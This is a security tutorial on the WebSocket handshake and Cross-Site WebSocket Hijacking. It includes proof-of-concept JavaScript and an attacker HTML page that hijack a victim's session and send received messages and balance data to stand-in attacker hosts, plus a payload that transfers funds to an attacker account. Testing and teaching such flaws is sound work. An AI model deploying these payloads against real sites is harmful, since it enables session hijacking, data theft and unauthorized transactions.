# Handshake Protocol & Cross-Site WebSocket Hijacking (CSWSH)

The WebSocket upgrade, what to verify on it, and the single most common WebSocket-specific flaw.

## Protocol Basics

### Client request (typical)

- **`Upgrade: websocket`** and **`Connection: Upgrade`** — required upgrade handshake.
- **`Sec-WebSocket-Key`** — base64 nonce; server hashes with the magic GUID and responds with **`Sec-WebSocket-Accept`**.
- **`Sec-WebSocket-Version: 13`** — current standard version for browser interoperability.

### Server response

- **`HTTP/1.1 101 Switching Protocols`** — handshake complete; subsequent frames are WebSocket binary/text frames per RFC.

```text
Client: HTTP GET + Upgrade headers
Server: 101 + Sec-WebSocket-Accept
Channel: framed messages (text/binary), ping/pong, close
```

## CSWSH — Condition

- The server **does not validate `Origin`** (or an equivalent binding) on the handshake, **and**
- The victim has an **active session** (cookie-based or browser-stored creds) to the target site.

A malicious page in the victim's browser may then open a WebSocket **as the victim** — like CSRF, but for a **persistent bidirectional channel** (read *and* write).

### Proof-of-concept (authorized targets only)

```javascript
const ws = new WebSocket('wss://vulnerable.example.com/messages');
ws.onopen = () => { ws.send('HELLO'); };
ws.onmessage = (event) => {
  fetch('https://attacker.example.net/?' + encodeURIComponent(event.data));
};
```

Confirm whether `Origin` is checked, whether cookies are sent (`SameSite` rules), and whether a subprotocol or custom header is required — missing checks increase CSWSH risk.

## CSWSH — Step-by-Step Exploitation

### Step 1: Confirm no Origin check

```text
# In Burp: intercept the WebSocket upgrade request
# Change Origin header to: https://attacker.com
# 101 Switching Protocols returned → no Origin validation
# 403/rejected → Origin is checked (test subdomain variants)
```

### Step 2: Craft attacker page

```html
<html>
<body>
<script>
const ws = new WebSocket('wss://target.com/ws');

ws.onopen = function() {
    // Connection established as victim (cookies sent automatically)
    ws.send(JSON.stringify({action: 'get_profile'}));
    ws.send(JSON.stringify({action: 'list_messages'}));
};

ws.onmessage = function(event) {
    // Exfiltrate all received messages
    fetch('https://attacker.com/collect', { method: 'POST', body: event.data });
};
</script>
</body>
</html>
```

### Step 3: Cookies and session behavior

```text
Browser behavior for WebSocket:
- Cookies for the target domain ARE sent automatically in the upgrade request
- SameSite=None cookies always sent
- SameSite=Lax cookies: NOT sent (WebSocket is not top-level navigation)
- SameSite=Strict cookies: NOT sent

Key question: is the session cookie SameSite=None or legacy (no SameSite attribute)?
→ Legacy cookies default to Lax in modern Chrome but None in older browsers
```

### Step 4: Read/write as victim

```javascript
ws.onopen = () => {
    // Write: perform actions as victim
    ws.send(JSON.stringify({ action: 'transfer', to: 'attacker_account', amount: 10000 }));
};

ws.onmessage = (e) => {
    const data = JSON.parse(e.data);
    if (data.type === 'balance') {
        // Read: exfiltrate sensitive data
        navigator.sendBeacon('https://attacker.com/data', JSON.stringify(data));
    }
};
```

The defense: validate `Origin` on the handshake, and/or bind auth to a non-cookie secret (first-message token, `Sec-WebSocket-Protocol`) so an attacker page can't ride ambient cookies.
